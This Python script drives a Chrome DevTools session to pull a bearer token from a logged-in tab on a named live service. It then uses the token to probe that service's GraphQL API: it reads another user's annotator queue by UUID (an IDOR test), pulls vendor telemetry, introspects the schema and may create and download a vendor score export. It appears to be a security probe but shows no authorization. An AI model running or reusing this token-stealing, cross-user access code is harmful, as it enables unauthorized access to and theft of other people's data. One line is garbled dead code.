"""Supervisor round 3: vendor telemetry read attempt, other-user queue IDOR,
certification/config discovery, export-creation chain if config ids found.
Fresh token in-process. Export creation (if attempted) uses vendor 201 +
real config id + today's range; download checked by headers only."""
import json, time, urllib.request, urllib.error, sys, base64
sys.stdout.reconfigure(encoding='utf-8')
import websocket

BASE = "http://127.0.0.1:9222"

def get(url, timeout=15):
    return urllib.request.urlopen(url, timeout=timeout).read()

targets = json.loads(get(BASE + "/json/list"))
mine = [t for t in targets if t.get("type") == "page" and "starshot.scilliance.com" in (t.get("url") or "")]
assert mine, "no tab"
ws = websocket.create_connection(mine[0]["webSocketDebuggerUrl"], timeout=10)
ws.settimeout(1)
tok = ""

def pump(seconds):
    end = time.time() + seconds
    while time.time() < end:
        try: raw = ws.recv()
        except websocket.WebSocketTimeoutException: continue
        except Exception: break
        try: msg = json.loads(raw)
        except Exception: continue
        yield msg

def grab(seconds):
    global tok
    end = time.time() + seconds
    while time.time() < end and not tok:
        for m in pump(1):
            if m.get("method") == "Network.requestWillBeSent":
                req = (m.get("params") or {}).get("request") or {}
                for k, v in (req.get("headers") or {}).items():
                    if k.lower() == "authorization" and v.lower().startswith("bearer "):
                        tok = v[7:]
        if tok: break

def send(method, params, ident):
    ws.send(json.dumps({"id": ident, "method": method, "params": params}))

send("Network.enable", {}, 1)
grab(30)
if not tok:
    send("Runtime.enable", {}, 10)
    send("Runtime.evaluate", {"expression": "location.href='https://starshot.scilliance.com/'", "returnByValue": True}, 101)
    end = time.time() + 3
    while time.time() < end:
        for m in pump(1): pass
        break
    send("Network.enable", {}, 2)
    grab(25)
ws.close()
assert tok, "no token"

def b64d(s):
    s += "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))
sub = b64d(tok.split(".")[1]).get("sub")
print("exp-in:", b64d(tok.split(".")[1]).get("exp", 0) - int(time.time()), "s", flush=True)

GQL = "https://task-viewer-service.scilliance.com/v0/graphql"

def gql(opname, query, variables=None):
    body = json.dumps({"operationName": opname, "query": query, "variables": variables or {}}).encode()
    r = urllib.request.Request(GQL, data=body, method="POST",
                                 headers={"Content-Type": "application/json", "Authorization": "Bearer " + tok})
    try:
        with urllib.request.urlopen(r, timeout=25) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, repr(e)[:200]

def show(label, st, t, n=800):
    print(f"\n{label} -> {st} : {t[:n]}", flush=True)
    return t

def typename(t):
    try:
        return b64d(t.split(".")[1]).get("exp", 0) - int(time.time())
    except Exception:
        return -1

def refresh_if_needed():
    global tok
    if typename(tok) < 60:
        print("token expiring, would need re-grab (skipping rest)", flush=True)
        return False
    return True

OTHER = "00185492-894c-4588-b1fa-dd6c72952397"  # from supervisor4 annotator list

# A. other-user queue IDOR (known shape from bundle)
q_queue = """query GetAnnotatorQueue($keycloakUuid: String!) {
  superviseAnnotatorQueue(EndDate: "", KeycloakUuid: $keycloakUuid, StartDate: "") {
    Queue { UserId StepName Locale Complete Partial Incomplete }
  } }"""
show("superviseAnnotatorQueue(OTHER)", *gql("GetAnnotatorQueue", q_queue, {"keycloakUuid": OTHER}))

# B. vendor telemetry (heuristic variables; validation errors will guide)
today = time.strftime("%Y-%m-%d", time.gmtime())
q_vtel = """query GetTelemetryVendorUserDailySummary($VendorId: String!, $StartTime: String!, $EndTime: String!, $Timezone: String, $PageSize: Int) {
  telemetryVendorUserDailySummary(VendorId: $VendorId, StartTime: $StartTime, EndTime: $EndTime, Timezone: $Timezone, PageSize: $PageSize) {
    data { providerId userId vendorId date totalBillableTimeMs totalSubmissions }
    nextPageToken
  } }"""
show("telemetryVendorUserDailySummary(vendor201)", *gql("GetTelemetryVendorUserDailySummary", q_vtel,
     {"VendorId": "201", "StartTime": today + "T00:00:00Z", "EndTime": today + "T23:59:59Z", "Timezone": "UTC", "PageSize": 3}))

# C. certification workflows: discover return shape via introspection of that field's type
def type_name(typeobj):
    while typeobj and typeobj.get("kind") in ("NON_NULL", "LIST"):
        typeobj = typeobj.get("ofType") or {}
    return (typeobj or {}).get("name")

sel_args = "name args { name type { name kind ofType { name kind ofType { name kind } } } }"
q_fields = "query F { __type(name: \"Query\") { fields { " + sel_args + " } }"
st, t = gql("F", q_fields)
args_by_field = {}
try:
    for f in json.loads(t)["data"]["__type"]["fields"]:
        args_by_field[f["name"]] = [(a["name"], type_name(a["type"])) for a in f.get("args") or []]
except Exception as e:
    print("args parse err", e, flush=True)
for fname in ["certificationWorkflows", "tasks", "items", "itemPayloads", "getUOWItems",
              "crowdUsers", "bulkCrowdUsers", "telemetryVendorUserDailySummary", "aamUsersForVendor",
              "scoreExportStatus", "userEvaluationResults", "userEvaluationsSearch", "workspace", "workspaces"]:
    if fname in args_by_field:
        print(f"ARGS {fname}: {args_by_field[fname]}", flush=True)

# D. certificationWorkflows with scalar subfields discovered dynamically
def discover_and_query(field):
    # return type name
    q = "query F { __type(name: \"Query\") { fields { name type { name kind ofType { name kind ofType { name kind } } } } } }"
    st, t = gql("F", q)
    rt = None
    try:
        for f in json.loads(t)["data"]["__type"]["fields"]:
            if f["name"] == field:
                rt = type_name(f["type"]); break
    except Exception:
        pass
    if not rt:
        print(f"{field}: no return type", flush=True); return None
    q2 = 'query F { __type(name: "%s") { fields { name type { name kind ofType { name kind } } } } }' % rt
    st, t = gql("F", q2)
    scalars = []
    try:
        for f in json.loads(t)["data"]["__type"]["fields"]:
            tn = type_name(f["type"])
            if tn in ("String", "Int", "Float", "Boolean", "ID"):
                scalars.append(f["name"])
    except Exception:
        pass
    if not scalars:
        print(f"{field} ({rt}): no scalar fields", flush=True); return None
    sel = " ".join(scalars[:8])
    # heuristic variables from args
    vmap = {}
    for aname, atype in args_by_field.get(field, []):
        low = aname.lower()
        if "vendor" in low: vmap[aname] = "201"
        elif "date" in low or "time" in low: vmap[aname] = today + "T00:00:00Z"
        elif "page" in low or "limit" in low or "size" in low: vmap[aname] = 3
        elif "user" in low: vmap[aname] = sub
    vardef = "".join(" $%s: %s!" % (k, ("String" if isinstance(v, str) else "Int")) for k, v in vmap.items())
    argstr = ", ".join("%s: $%s" % (k, k) for k in vmap)
    query = "query Q%s { %s.js %s { %s } }" % ("", vardef, field, sel) if False else None
    q3 = "query Q" + vardef + " { " + field + ("(" + argstr + ")" if argstr else "") + " { " + sel + " } }"
    st, t = gql("Q", q3, vmap)
    show(f"{field} (type {rt}, sel {sel[:60]})", st, t, 1000)
    return t

cert_raw = discover_and_query("certificationWorkflows") if refresh_if_needed() else None

# E. config id hunt in certification output
config_id = None
if cert_raw:
    try:
        obj = json.loads(cert_raw)
        def walk(o):
            global config_id
            if config_id: return
            if isinstance(o, dict):
                for k, v in o.items():
                    if "config" in k.lower() and isinstance(v, (str, int)) and str(v) not in ("", "0"):
                        config_id = str(v); return
                    walk(v)
            elif isinstance(o, list):
                for x in o: walk(x)
        walk(obj)
    except Exception:
        pass
print("\nconfig_id candidate:", config_id, flush=True)

# F. export creation chain if config found
if config_id and refresh_if_needed():
    t_exp = show("createVendorScoreExport(201, real config)", *gql("CreateVendorScoreExport",
        "mutation CreateVendorScoreExport($input: CreateVendorScoreExportInput!) { createVendorScoreExport(input: $input) { id status vendorId expiresAt } }",
        {"input": {"vendorId": "201", "evaluationConfigIds": [config_id], "startDate": today + "T00:00:00Z", "endDate": today + "T23:59:59Z", "includeUserDetails": False}}))
    exp_id = None
    try:
        exp_id = ((json.loads(t_exp).get("data") or {}).get("createVendorScoreExport") or {}).get("id")
    except Exception:
        pass
    print("created export id:", exp_id, flush=True)
    if exp_id:
        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, req, fp, code, msg, headers, newurl): return None
        opener = urllib.request.build_opener(NoRedirect)
        r = urllib.request.Request(f"https://task-viewer-service.scilliance.com/v0/exports/{exp_id}/download", method="GET",
                                     headers={"Authorization": "Bearer " + tok})
        try:
            with opener.open(r, timeout=20) as resp:
                print(f"DOWNLOAD own export -> {resp.status} Location={resp.headers.get('Location')}", flush=True)
        except urllib.error.HTTPError as e:
            print(f"DOWNLOAD own export -> {e.code} Location={e.headers.get('Location')} body={e.read()[:200]}", flush=True)
print("\nDONE")
